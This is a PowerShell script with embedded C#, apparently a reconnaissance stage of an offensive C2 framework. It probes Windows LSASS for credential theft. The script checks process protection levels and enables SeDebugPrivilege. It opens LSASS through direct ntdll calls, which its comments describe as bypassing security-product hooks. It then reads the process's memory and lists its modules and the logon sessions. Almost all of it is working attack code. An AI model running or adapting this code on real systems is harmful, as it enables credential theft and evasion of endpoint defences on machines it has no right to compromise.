$ErrorActionPreference = "Continue"
Write-Output "=== ITERATION 2: LSASS DIRECT READ (LaraC2 Proven Method) ==="
Write-Output "Host: $env:COMPUTERNAME | User: $(whoami) | PID: $PID"
Write-Output "Time: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"

# --- STEP 1: Check our own PPL context ---
Write-Output "`n[SELF_PPL_CHECK]"
$pplCode = @"
using System;
using System.Runtime.InteropServices;
public class PplCheck {
    [DllImport("ntdll.dll")]
    public static extern int NtQueryInformationProcess(IntPtr h, int cls, IntPtr info, uint len, out uint retLen);
    [DllImport("kernel32.dll")]
    public static extern IntPtr GetCurrentProcess();
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr OpenProcess(uint access, bool inherit, int pid);
    [DllImport("kernel32.dll")]
    public static extern bool CloseHandle(IntPtr h);

    public static string CheckPPL(int pid) {
        IntPtr h;
        if (pid == 0) {
            h = GetCurrentProcess();
        } else {
            h = OpenProcess(0x1000, false, pid); // QUERY_LIMITED
            if (h == IntPtr.Zero) return "OPEN_FAILED_" + Marshal.GetLastWin32Error();
        }
        IntPtr buf = Marshal.AllocHGlobal(4);
        Marshal.WriteInt32(buf, 0);
        uint retLen = 0;
        int status = NtQueryInformationProcess(h, 61, buf, 1, out retLen);
        if (status != 0) { Marshal.FreeHGlobal(buf); if(pid>0)CloseHandle(h); return "QUERY_FAILED_0x" + status.ToString("X8"); }
        byte ppl = Marshal.ReadByte(buf);
        Marshal.FreeHGlobal(buf);
        if(pid>0) CloseHandle(h);
        int pplType = ppl & 0x07;
        int signer = (ppl >> 4) & 0x0F;
        string typeStr = pplType == 0 ? "None" : pplType == 1 ? "PPL" : pplType == 2 ? "PP" : "?";
        string signerStr = signer == 0 ? "None" : signer == 1 ? "Authenticode" : signer == 3 ? "Antimalware" : signer == 4 ? "Lsa" : signer == 5 ? "Windows" : signer == 6 ? "WinTcb" : "Unknown(" + signer + ")";
        return "Type=" + typeStr + " Signer=" + signerStr + " Raw=0x" + ppl.ToString("X2");
    }
}
"@
try {
    Add-Type -TypeDefinition $pplCode -Language CSharp
    $selfPpl = [PplCheck]::CheckPPL(0)
    Write-Output "  Self PPL: $selfPpl"

    # Check parent (SenseIR)
    $parentPid = (Get-WmiObject Win32_Process -Filter "ProcessId=$PID").ParentProcessId
    $parentProc = Get-Process -Id $parentPid -ErrorAction SilentlyContinue
    Write-Output "  Parent: PID=$parentPid Name=$($parentProc.Name)"
    $parentPpl = [PplCheck]::CheckPPL($parentPid)
    Write-Output "  Parent PPL: $parentPpl"

    # Check LSASS
    $lsassPid = (Get-Process lsass).Id
    Write-Output "  LSASS PID: $lsassPid"
    $lsassPpl = [PplCheck]::CheckPPL($lsassPid)
    Write-Output "  LSASS PPL: $lsassPpl"
} catch { Write-Output "  PPL check error: $_" }

# --- STEP 2: NtOpenProcess LSASS (LaraC2 method - ntdll direct, bypass kernel32 hooks) ---
Write-Output "`n[NTOPEN_LSASS]"
$lsassCode = @"
using System;
using System.Runtime.InteropServices;
public class LsassR2 {
    [DllImport("ntdll.dll")]
    public static extern int NtOpenProcess(out IntPtr ProcessHandle, int DesiredAccess,
        ref OBJECT_ATTRIBUTES ObjectAttributes, ref CLIENT_ID ClientId);
    [DllImport("ntdll.dll")]
    public static extern int NtReadVirtualMemory(IntPtr ProcessHandle, IntPtr BaseAddress,
        byte[] Buffer, uint NumberOfBytesToRead, out uint NumberOfBytesRead);
    [DllImport("ntdll.dll")]
    public static extern int NtClose(IntPtr Handle);
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr OpenProcess(uint access, bool inherit, int pid);
    [DllImport("kernel32.dll")]
    public static extern bool CloseHandle(IntPtr h);
    [DllImport("advapi32.dll", SetLastError=true)]
    public static extern bool OpenProcessToken(IntPtr h, uint access, out IntPtr token);
    [DllImport("advapi32.dll", SetLastError=true)]
    public static extern bool LookupPrivilegeValue(string sys, string name, out long luid);
    [DllImport("advapi32.dll", SetLastError=true)]
    public static extern bool AdjustTokenPrivileges(IntPtr token, bool disableAll,
        ref TOKEN_PRIVILEGES newState, int bufLen, IntPtr prev, IntPtr retLen);
    [DllImport("kernel32.dll")]
    public static extern IntPtr GetCurrentProcess();
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern bool K32EnumProcessModules(IntPtr h, IntPtr[] mods, uint cb, out uint needed);
    [DllImport("kernel32.dll", SetLastError=true, CharSet=CharSet.Unicode)]
    public static extern uint K32GetModuleFileNameExW(IntPtr h, IntPtr mod, System.Text.StringBuilder name, uint sz);
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern bool K32GetModuleInformation(IntPtr h, IntPtr mod, out MODULEINFO info, uint cb);

    [StructLayout(LayoutKind.Sequential)]
    public struct OBJECT_ATTRIBUTES {
        public int Length; public IntPtr RootDirectory; public IntPtr ObjectName;
        public uint Attributes; public IntPtr SecurityDescriptor; public IntPtr SecurityQualityOfService;
    }
    [StructLayout(LayoutKind.Sequential)]
    public struct CLIENT_ID { public IntPtr UniqueProcess; public IntPtr UniqueThread; }
    [StructLayout(LayoutKind.Sequential)]
    public struct TOKEN_PRIVILEGES { public int Count; public long Luid; public int Attr; }
    [StructLayout(LayoutKind.Sequential)]
    public struct MODULEINFO { public IntPtr lpBaseOfDll; public uint SizeOfImage; public IntPtr EntryPoint; }

    public const int PROCESS_ALL_ACCESS = 0x001FFFFF;
    public const int PROCESS_VM_READ = 0x0010;
    public const int PROCESS_QUERY_INFORMATION = 0x0400;

    public static bool NtSuccess(int status) { return status >= 0; }

    public static string EnablePriv(string privName) {
        IntPtr tok;
        if (!OpenProcessToken(GetCurrentProcess(), 0x0028, out tok)) return "TOKEN_FAIL";
        long luid;
        LookupPrivilegeValue(null, privName, out luid);
        TOKEN_PRIVILEGES tp = new TOKEN_PRIVILEGES { Count = 1, Luid = luid, Attr = 2 };
        AdjustTokenPrivileges(tok, false, ref tp, 0, IntPtr.Zero, IntPtr.Zero);
        int err = Marshal.GetLastWin32Error();
        CloseHandle(tok);
        return err == 0 ? "OK" : "ADJ_ERR_" + err;
    }

    public static string TryOpenLsass(int pid) {
        string result = "";

        // Enable SeDebugPrivilege first
        string privResult = EnablePriv("SeDebugPrivilege");
        result += "SeDebug=" + privResult + " | ";

        // Method 1: NtOpenProcess FULL_ACCESS (ntdll direct - bypasses kernel32 hooks)
        OBJECT_ATTRIBUTES oa = new OBJECT_ATTRIBUTES();
        oa.Length = Marshal.SizeOf(oa);
        CLIENT_ID cid = new CLIENT_ID();
        cid.UniqueProcess = (IntPtr)pid;

        IntPtr hProc = IntPtr.Zero;
        int ntStatus = NtOpenProcess(out hProc, PROCESS_ALL_ACCESS, ref oa, ref cid);
        if (NtSuccess(ntStatus) && hProc != IntPtr.Zero) {
            result += "NtOpen_FULL=OK(0x" + hProc.ToString("X") + ") | ";
            // Try reading first 16 bytes from LSASS
            byte[] buf = new byte[16];
            uint read = 0;
            int readStatus = NtReadVirtualMemory(hProc, (IntPtr)0x7FFE0000, buf, 16, out read);
            if (NtSuccess(readStatus)) {
                string hex = "";
                for (int i = 0; i < (int)read && i < 16; i++) hex += buf[i].ToString("X2") + " ";
                result += "NtRead_KUSER=" + read + "bytes(" + hex.Trim() + ") | ";
            } else {
                result += "NtRead_KUSER=FAIL_0x" + readStatus.ToString("X8") + " | ";
            }
            NtClose(hProc);
            return result;
        }
        result += "NtOpen_FULL=FAIL_0x" + ntStatus.ToString("X8") + " | ";

        // Method 2: NtOpenProcess VM_READ + QUERY_INFO
        hProc = IntPtr.Zero;
        ntStatus = NtOpenProcess(out hProc, PROCESS_VM_READ | PROCESS_QUERY_INFORMATION, ref oa, ref cid);
        if (NtSuccess(ntStatus) && hProc != IntPtr.Zero) {
            result += "NtOpen_VMREAD=OK(0x" + hProc.ToString("X") + ") | ";
            byte[] buf = new byte[16];
            uint read = 0;
            int readStatus = NtReadVirtualMemory(hProc, (IntPtr)0x7FFE0000, buf, 16, out read);
            if (NtSuccess(readStatus)) {
                string hex = "";
                for (int i = 0; i < (int)read && i < 16; i++) hex += buf[i].ToString("X2") + " ";
                result += "NtRead=" + read + "bytes(" + hex.Trim() + ") | ";
            } else {
                result += "NtRead=FAIL_0x" + readStatus.ToString("X8") + " | ";
            }
            NtClose(hProc);
            return result;
        }
        result += "NtOpen_VMREAD=FAIL_0x" + ntStatus.ToString("X8") + " | ";

        // Method 3: kernel32 OpenProcess FULL (fallback)
        hProc = OpenProcess((uint)PROCESS_ALL_ACCESS, false, pid);
        if (hProc != IntPtr.Zero) {
            result += "k32_FULL=OK(0x" + hProc.ToString("X") + ") | ";
            CloseHandle(hProc);
            return result;
        }
        int e1 = Marshal.GetLastWin32Error();
        result += "k32_FULL=FAIL_" + e1 + " | ";

        // Method 4: kernel32 VM_READ (reduced)
        hProc = OpenProcess((uint)(PROCESS_VM_READ | PROCESS_QUERY_INFORMATION), false, pid);
        if (hProc != IntPtr.Zero) {
            result += "k32_VMREAD=OK | ";
            CloseHandle(hProc);
            return result;
        }
        int e2 = Marshal.GetLastWin32Error();
        result += "k32_VMREAD=FAIL_" + e2 + " | ";

        // Method 5: QUERY_LIMITED only
        hProc = OpenProcess(0x1000, false, pid);
        if (hProc != IntPtr.Zero) {
            result += "QUERY_LIMITED=OK | ";
            CloseHandle(hProc);
            return result;
        }
        result += "ALL_DENIED";
        return result;
    }

    public static string EnumModules(int pid) {
        // Open with whatever access we can get
        OBJECT_ATTRIBUTES oa = new OBJECT_ATTRIBUTES();
        oa.Length = Marshal.SizeOf(oa);
        CLIENT_ID cid = new CLIENT_ID();
        cid.UniqueProcess = (IntPtr)pid;
        IntPtr hProc;
        int st = NtOpenProcess(out hProc, PROCESS_VM_READ | PROCESS_QUERY_INFORMATION, ref oa, ref cid);
        if (!NtSuccess(st) || hProc == IntPtr.Zero) {
            hProc = OpenProcess(0x0410, false, pid);
            if (hProc == IntPtr.Zero) return "OPEN_FAIL";
        }
        IntPtr[] mods = new IntPtr[512];
        uint needed = 0;
        if (!K32EnumProcessModules(hProc, mods, (uint)(IntPtr.Size * 512), out needed))
            { NtClose(hProc); return "ENUM_FAIL_" + Marshal.GetLastWin32Error(); }
        int modCount = (int)(needed / (uint)IntPtr.Size);
        string result = "Modules=" + modCount + ": ";
        for (int i = 0; i < modCount && i < 8; i++) {
            var sb = new System.Text.StringBuilder(260);
            K32GetModuleFileNameExW(hProc, mods[i], sb, 260);
            string name = sb.ToString();
            int lastSlash = name.LastIndexOf('\\');
            if (lastSlash >= 0) name = name.Substring(lastSlash + 1);
            MODULEINFO mi;
            K32GetModuleInformation(hProc, mods[i], out mi, (uint)Marshal.SizeOf(typeof(MODULEINFO)));
            result += name + "(0x" + mi.lpBaseOfDll.ToString("X") + "," + mi.SizeOfImage + ") ";
        }
        NtClose(hProc);
        return result;
    }
}
"@
try {
    Add-Type -TypeDefinition $lsassCode -Language CSharp
    $lsassPid = (Get-Process lsass).Id
    $openResult = [LsassR2]::TryOpenLsass($lsassPid)
    Write-Output "  LSASS open result: $openResult"

    # Try module enumeration
    $modResult = [LsassR2]::EnumModules($lsassPid)
    Write-Output "  LSASS modules: $modResult"
} catch { Write-Output "  LSASS access error: $_" }

# --- STEP 3: Logon Session Enumeration (secur32 - works regardless of LSASS handle) ---
Write-Output "`n[LOGON_SESSIONS]"
$logonCode = @"
using System;
using System.Runtime.InteropServices;
public class LogonEnum {
    [DllImport("secur32.dll")]
    public static extern int LsaEnumerateLogonSessions(out uint count, out IntPtr list);
    [DllImport("secur32.dll")]
    public static extern int LsaGetLogonSessionData(IntPtr logonId, out IntPtr data);
    [DllImport("secur32.dll")]
    public static extern int LsaFreeReturnBuffer(IntPtr buf);

    [StructLayout(LayoutKind.Sequential)]
    public struct LSA_UNICODE_STRING { public ushort Length; public ushort MaxLength; public IntPtr Buffer; }

    public static string EnumSessions() {
        uint count; IntPtr list;
        int status = LsaEnumerateLogonSessions(out count, out list);
        if (status != 0) return "ENUM_FAIL_0x" + status.ToString("X8");
        string result = "Sessions=" + count + ": ";
        int luidSize = Marshal.SizeOf(typeof(long));
        int shown = 0;
        for (uint i = 0; i < count && shown < 10; i++) {
            IntPtr luidPtr = new IntPtr(list.ToInt64() + i * luidSize);
            IntPtr dataPtr;
            int st2 = LsaGetLogonSessionData(luidPtr, out dataPtr);
            if (st2 == 0 && dataPtr != IntPtr.Zero) {
                // Read LogonType at offset 32 (after LUID + UserName + Domain)
                try {
                    // Simple: just read domain\user from known offsets
                    // SECURITY_LOGON_SESSION_DATA layout varies, read UserName (offset 16) and LogonDomain (offset 24)
                    LSA_UNICODE_STRING userName = (LSA_UNICODE_STRING)Marshal.PtrToStructure(
                        new IntPtr(dataPtr.ToInt64() + 16), typeof(LSA_UNICODE_STRING));
                    LSA_UNICODE_STRING domain = (LSA_UNICODE_STRING)Marshal.PtrToStructure(
                        new IntPtr(dataPtr.ToInt64() + 24), typeof(LSA_UNICODE_STRING));
                    string user = userName.Length > 0 ? Marshal.PtrToStringUni(userName.Buffer, userName.Length / 2) : "";
                    string dom = domain.Length > 0 ? Marshal.PtrToStringUni(domain.Buffer, domain.Length / 2) : "";
                    if (user.Length > 0) {
                        result += dom + "\\" + user + " ";
                        shown++;
                    }
                } catch { }
                LsaFreeReturnBuffer(dataPtr);
            }
        }
        LsaFreeReturnBuffer(list);
        return result;
    }
}
"@
try {
    Add-Type -TypeDefinition $logonCode -Language CSharp
    $sessions = [LogonEnum]::EnumSessions()
    Write-Output "  $sessions"
} catch { Write-Output "  Logon enum error: $_" }

# --- STEP 4: OS Build from KUSER_SHARED_DATA (0x7FFE0000 + 0x26C) ---
Write-Output "`n[OS_BUILD]"
try {
    $buildPtr = [System.Runtime.InteropServices.Marshal]::ReadInt32([IntPtr]0x7FFE026C)
    $majorPtr = [System.Runtime.InteropServices.Marshal]::ReadInt32([IntPtr]0x7FFE0260)
    $minorPtr = [System.Runtime.InteropServices.Marshal]::ReadInt32([IntPtr]0x7FFE0264)
    Write-Output "  OS: $majorPtr.$minorPtr Build $buildPtr (from KUSER_SHARED_DATA)"
    if ($buildPtr -ge 22000) {
        Write-Output "  WARNING: Win11+ LSASS may run as PPL-Lsa (0x41) > Antimalware (0x31)"
        Write-Output "  PPL-Lsa > PPL-Antimalware = LSASS access will be DENIED from our context"
    } elseif ($buildPtr -ge 19041) {
        Write-Output "  Win10 20H1+: LSASS PPL depends on RunAsPPL registry setting"
    }
} catch { Write-Output "  KUSER read failed: $_" }

Write-Output "`n=== DONE ==="
